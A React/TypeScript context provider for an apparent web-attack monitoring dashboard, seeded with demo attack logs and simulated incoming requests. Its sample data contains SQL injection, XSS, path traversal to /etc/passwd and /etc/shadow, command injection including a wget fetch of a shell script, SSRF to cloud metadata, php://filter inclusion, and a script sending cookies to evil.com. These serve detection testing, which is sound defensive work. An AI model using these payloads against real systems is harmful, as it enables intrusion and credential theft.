import React, { createContext, useContext, useState, useCallback, useEffect } from 'react';
import { 
  AttackLog, 
  DetectionResult, 
  detectAttack, 
  createAttackLog,
  AttackType,
  SeverityLevel 
} from '@/lib/attackDetection';

interface SecurityContextType {
  attackLogs: AttackLog[];
  isMonitoring: boolean;
  stats: SecurityStats;
  addAttack: (detection: DetectionResult, userAgent?: string) => void;
  analyzeUrl: (url: string, sourceIP?: string, method?: string) => DetectionResult;
  clearLogs: () => void;
  toggleMonitoring: () => void;
  exportLogs: (format: 'json' | 'csv') => void;
}

interface SecurityStats {
  totalAttacks: number;
  blockedAttacks: number;
  attacksByType: Record<AttackType, number>;
  attacksBySeverity: Record<SeverityLevel, number>;
  attacksPerHour: number[];
  topSourceIPs: { ip: string; count: number }[];
  threatLevel: 'SAFE' | 'LOW' | 'MODERATE' | 'HIGH' | 'CRITICAL';
}

const SecurityContext = createContext<SecurityContextType | undefined>(undefined);

export function useSecurityContext() {
  const context = useContext(SecurityContext);
  if (!context) {
    throw new Error('useSecurityContext must be used within a SecurityProvider');
  }
  return context;
}

// Generate sample attack data for demonstration
function generateSampleAttacks(): AttackLog[] {
  const sampleAttacks: AttackLog[] = [
    {
      id: 'ATK-DEMO-001',
      timestamp: new Date(Date.now() - 1000 * 60 * 5),
      attackType: 'SQL_INJECTION',
      severity: 'CRITICAL',
      sourceIP: '192.168.1.105',
      targetURL: "/api/users?id=1' OR '1'='1",
      payload: "1' OR '1'='1",
      blocked: true,
      confidence: 95,
      userAgent: 'Mozilla/5.0 (Linux; sqlmap/1.5)',
      requestMethod: 'GET',
    },
    {
      id: 'ATK-DEMO-002',
      timestamp: new Date(Date.now() - 1000 * 60 * 12),
      attackType: 'XSS',
      severity: 'HIGH',
      sourceIP: '10.0.0.55',
      targetURL: '/search?q=<script>alert(document.cookie)</script>',
      payload: '<script>alert(document.cookie)</script>',
      blocked: true,
      confidence: 92,
      userAgent: 'Mozilla/5.0 (Windows NT 10.0)',
      requestMethod: 'GET',
    },
    {
      id: 'ATK-DEMO-003',
      timestamp: new Date(Date.now() - 1000 * 60 * 25),
      attackType: 'DIRECTORY_TRAVERSAL',
      severity: 'HIGH',
      sourceIP: '172.16.0.33',
      targetURL: '/files?path=../../../etc/passwd',
      payload: '../../../etc/passwd',
      blocked: true,
      confidence: 88,
      userAgent: 'curl/7.68.0',
      requestMethod: 'GET',
    },
    {
      id: 'ATK-DEMO-004',
      timestamp: new Date(Date.now() - 1000 * 60 * 45),
      attackType: 'COMMAND_INJECTION',
      severity: 'CRITICAL',
      sourceIP: '203.0.113.50',
      targetURL: '/ping?host=localhost;cat /etc/passwd',
      payload: 'localhost;cat /etc/passwd',
      blocked: true,
      confidence: 96,
      userAgent: 'Python-urllib/3.9',
      requestMethod: 'POST',
    },
    {
      id: 'ATK-DEMO-005',
      timestamp: new Date(Date.now() - 1000 * 60 * 60),
      attackType: 'SSRF',
      severity: 'HIGH',
      sourceIP: '198.51.100.20',
      targetURL: '/proxy?url=http://169.254.169.254/latest/meta-data/',
      payload: 'http://169.254.169.254/latest/meta-data/',
      blocked: true,
      confidence: 91,
      userAgent: 'Mozilla/5.0 (compatible)',
      requestMethod: 'GET',
    },
    {
      id: 'ATK-DEMO-006',
      timestamp: new Date(Date.now() - 1000 * 60 * 90),
      attackType: 'SQL_INJECTION',
      severity: 'CRITICAL',
      sourceIP: '192.168.1.105',
      targetURL: "/login?user=admin'--&pass=x",
      payload: "admin'--",
      blocked: true,
      confidence: 89,
      userAgent: 'sqlmap/1.5',
      requestMethod: 'POST',
    },
    {
      id: 'ATK-DEMO-007',
      timestamp: new Date(Date.now() - 1000 * 60 * 120),
      attackType: 'FILE_INCLUSION',
      severity: 'CRITICAL',
      sourceIP: '10.0.0.88',
      targetURL: '/page?file=php://filter/convert.base64-encode/resource=config.php',
      payload: 'php://filter/convert.base64-encode/resource=config.php',
      blocked: true,
      confidence: 94,
      userAgent: 'Mozilla/5.0',
      requestMethod: 'GET',
    },
    {
      id: 'ATK-DEMO-008',
      timestamp: new Date(Date.now() - 1000 * 60 * 180),
      attackType: 'XSS',
      severity: 'HIGH',
      sourceIP: '172.16.0.99',
      targetURL: '/comment?text=<img src=x onerror=alert(1)>',
      payload: '<img src=x onerror=alert(1)>',
      blocked: true,
      confidence: 90,
      userAgent: 'XSStrike/3.1.5',
      requestMethod: 'POST',
    },
  ];
  
  return sampleAttacks;
}

function calculateThreatLevel(stats: Partial<SecurityStats>): 'SAFE' | 'LOW' | 'MODERATE' | 'HIGH' | 'CRITICAL' {
  const critical = stats.attacksBySeverity?.CRITICAL || 0;
  const high = stats.attacksBySeverity?.HIGH || 0;
  const total = stats.totalAttacks || 0;
  
  if (critical > 5 || total > 50) return 'CRITICAL';
  if (critical > 2 || high > 10 || total > 30) return 'HIGH';
  if (critical > 0 || high > 5 || total > 15) return 'MODERATE';
  if (total > 5) return 'LOW';
  return 'SAFE';
}

export function SecurityProvider({ children }: { children: React.ReactNode }) {
  const [attackLogs, setAttackLogs] = useState<AttackLog[]>(generateSampleAttacks);
  const [isMonitoring, setIsMonitoring] = useState(true);
  
  const stats: SecurityStats = React.useMemo(() => {
    const attacksByType: Record<string, number> = {};
    const attacksBySeverity: Record<string, number> = {};
    const ipCounts: Record<string, number> = {};
    
    for (const log of attackLogs) {
      attacksByType[log.attackType] = (attacksByType[log.attackType] || 0) + 1;
      attacksBySeverity[log.severity] = (attacksBySeverity[log.severity] || 0) + 1;
      ipCounts[log.sourceIP] = (ipCounts[log.sourceIP] || 0) + 1;
    }
    
    // Calculate attacks per hour (last 24 hours)
    const now = Date.now();
    const attacksPerHour: number[] = Array(24).fill(0);
    for (const log of attackLogs) {
      const hoursAgo = Math.floor((now - log.timestamp.getTime()) / (1000 * 60 * 60));
      if (hoursAgo < 24) {
        attacksPerHour[23 - hoursAgo]++;
      }
    }
    
    const topSourceIPs = Object.entries(ipCounts)
      .map(([ip, count]) => ({ ip, count }))
      .sort((a, b) => b.count - a.count)
      .slice(0, 5);
    
    const partial = {
      totalAttacks: attackLogs.length,
      blockedAttacks: attackLogs.filter(l => l.blocked).length,
      attacksByType: attacksByType as Record<AttackType, number>,
      attacksBySeverity: attacksBySeverity as Record<SeverityLevel, number>,
      attacksPerHour,
      topSourceIPs,
    };
    
    const result: SecurityStats = {
      ...partial,
      threatLevel: calculateThreatLevel(partial),
    };
    
    return result;
  }, [attackLogs]);
  
  const addAttack = useCallback((detection: DetectionResult, userAgent?: string) => {
    const log = createAttackLog(detection, userAgent);
    if (log) {
      setAttackLogs(prev => [log, ...prev]);
    }
  }, []);
  
  const analyzeUrl = useCallback((url: string, sourceIP?: string, method?: string) => {
    const detection = detectAttack(url, sourceIP, method);
    if (detection.isAttack && isMonitoring) {
      addAttack(detection);
    }
    return detection;
  }, [addAttack, isMonitoring]);
  
  const clearLogs = useCallback(() => {
    setAttackLogs([]);
  }, []);
  
  const toggleMonitoring = useCallback(() => {
    setIsMonitoring(prev => !prev);
  }, []);
  
  const exportLogs = useCallback((format: 'json' | 'csv') => {
    let content: string;
    let filename: string;
    let mimeType: string;
    
    if (format === 'json') {
      content = JSON.stringify(attackLogs, null, 2);
      filename = `sentinel-logs-${new Date().toISOString().slice(0, 10)}.json`;
      mimeType = 'application/json';
    } else {
      const headers = ['ID', 'Timestamp', 'Attack Type', 'Severity', 'Source IP', 'Target URL', 'Payload', 'Blocked', 'Confidence', 'Method'];
      const rows = attackLogs.map(log => [
        log.id,
        log.timestamp.toISOString(),
        log.attackType,
        log.severity,
        log.sourceIP,
        `"${log.targetURL.replace(/"/g, '""')}"`,
        `"${log.payload.replace(/"/g, '""')}"`,
        log.blocked,
        log.confidence,
        log.requestMethod,
      ].join(','));
      content = [headers.join(','), ...rows].join('\n');
      filename = `sentinel-logs-${new Date().toISOString().slice(0, 10)}.csv`;
      mimeType = 'text/csv';
    }
    
    const blob = new Blob([content], { type: mimeType });
    const url = URL.createObjectURL(blob);
    const a = document.createElement('a');
    a.href = url;
    a.download = filename;
    a.click();
    URL.revokeObjectURL(url);
  }, [attackLogs]);
  
  // Simulate real-time attacks periodically
  useEffect(() => {
    if (!isMonitoring) return;
    
    const sampleUrls = [
      "/api/search?q=' UNION SELECT * FROM users--",
      "/page?id=<script>document.location='http://evil.com/'+document.cookie</script>",
      "/download?file=../../../../etc/shadow",
      "/exec?cmd=;wget http://malware.com/shell.sh",
      "/fetch?url=http://127.0.0.1:6379/",
    ];
    
    const sourceIPs = ['192.168.1.100', '10.0.0.50', '172.16.0.25', '203.0.113.10', '198.51.100.5'];
    
    const interval = setInterval(() => {
      if (Math.random() > 0.7) { // 30% chance of new attack
        const url = sampleUrls[Math.floor(Math.random() * sampleUrls.length)];
        const ip = sourceIPs[Math.floor(Math.random() * sourceIPs.length)];
        analyzeUrl(url, ip, 'GET');
      }
    }, 15000); // Every 15 seconds
    
    return () => clearInterval(interval);
  }, [isMonitoring, analyzeUrl]);
  
  return (
    <SecurityContext.Provider value={{
      attackLogs,
      isMonitoring,
      stats,
      addAttack,
      analyzeUrl,
      clearLogs,
      toggleMonitoring,
      exportLogs,
    }}>
      {children}
    </SecurityContext.Provider>
  );
}
